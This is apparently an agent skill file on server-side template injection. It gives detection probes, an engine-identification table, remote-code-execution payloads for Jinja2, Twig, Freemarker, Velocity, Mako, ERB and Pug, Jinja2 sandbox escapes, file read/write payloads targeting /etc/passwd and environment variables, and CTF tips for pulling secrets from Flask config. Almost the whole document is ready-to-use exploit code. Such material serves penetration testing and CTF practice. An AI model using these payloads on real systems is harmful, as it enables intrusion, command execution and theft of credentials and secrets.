---
name: ssti
description: Server-Side Template Injection detection and exploitation for Jinja2, Twig, Freemarker, Velocity, Mako, ERB, and other template engines.
---

# Server-Side Template Injection (SSTI)

## Detection Probes

Inject mathematical expressions and check if the server evaluates them:

```
{{7*7}}       → 49 confirms expression evaluation
${7*7}        → 49 confirms interpolation
#{7*7}        → 49 confirms expression
{{7*'7'}}     → 7777777 confirms Jinja2/Twig (string multiplication)
{{7*'7'}}     → 49 confirms ERB (math)
${7*7}        → 49 confirms Velocity/Freemarker
*{7*7}        → 49 confirms Thymeleaf
```

If the probe string appears unchanged in the output, the context is not vulnerable. If the mathematical result appears, SSTI is confirmed.

## Engine Identification

| Probe | Jinja2 | Twig | Freemarker | Velocity | Mako | ERB |
|---|---|---|---|---|---|---|
| `{{7*7}}` | 49 | 49 | 49 | raw | raw | raw |
| `${7*7}` | raw | raw | 49 | 49 | raw | 49 |
| `{{7*'7'}}` | 7777777 | 7777777 | error | raw | raw | raw |
| `#{7*7}` | raw | raw | 49 | raw | raw | raw |
| `<%= 7*7 %>` | raw | raw | raw | raw | raw | 49 |
| `<% 7*7 %>` | raw | raw | raw | raw | 49 | raw |

## RCE Payloads by Engine

### Jinja2 (Python)

```python
# Basic RCE
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# Via __mro__ traversal
{{''.__class__.__mro__[1].__subclasses__()}}
# Find subprocess.Popen or os._wrap_close in subclass list, then:
{{''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate()[0]}}

# Shorter payload (if not sandboxed)
{{request.__class__.__mro__[1].__subclasses__()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}

# Read file
{{config.__class__.__init__.__globals__['__builtins__']['open']('/etc/passwd').read()}}
```

### Twig (PHP)

```php
# RCE
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# Via Twig extension
{{['id']|filter('system')}}

# Read file
{{include('/etc/passwd')}}
```

### Freemarker (Java)

```ftl
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

<#assign ex="freemarker.template.utility.ObjectConstructor"?new()>
<#assign br=ex("java.io.BufferedReader",ex("java.io.FileReader","/etc/passwd"))>
<#assign line=br.readLine()>${line}
```

### Velocity (Java)

```velocity
#set($e="e")
$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
```

### Mako (Python)

```python
<%
import os
x=os.popen('id').read()
%>
${x}
```

### ERB (Ruby)

```ruby
<%= system('id') %>
<%= `id` %>
<%= IO.read('/etc/passwd') %>
```

### Pug/Jade (Node.js)

```javascript
#{function(){localLoad=global.process.mainModule.constructor._load;sh=localLoad("child_process").execSync('id');return sh}()}
```

## Sandbox Escapes (Jinja2)

When `__builtins__` is stripped or the environment is sandboxed:

```python
# Access via __globals__ chain
{{lipsum.__globals__}}
{{cycler.__init__.__globals__}}
{{joiner.__init__.__globals__}}
{{namespace.__init__.__globals__}}

# Find os module
{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Via request object
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Via config object (Flask)
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

## File Operations

```python
# Read
{{''.__class__.__mro__[1].__subclasses__()[INDEX]('/etc/passwd').read()}}

# Write (find open subclass)
{{config.__class__.__init__.__globals__['__builtins__']['open']('/tmp/pwn','w').write('content')}}
```

## CTF Patterns

1. Inject probe, identify engine from the decision tree above.
2. Enumerate subclasses with `__mro__` to find exploitable classes (subprocess.Popen, os._wrap_close, warnings.catch_warnings).
3. Flag is often in environment variables: read `/proc/self/environ` or use `os.environ`.
4. Check `config` object in Flask/Jinja2 apps. Secret keys, database URIs, and flags are sometimes stored there.
5. If direct RCE is blocked, try reading the flag file directly with file read payloads.
6. Some challenges strip `{{` and `}}`. Try `{% print 7*7 %}` or `{% set x = 7*7 %}{{x}}`.
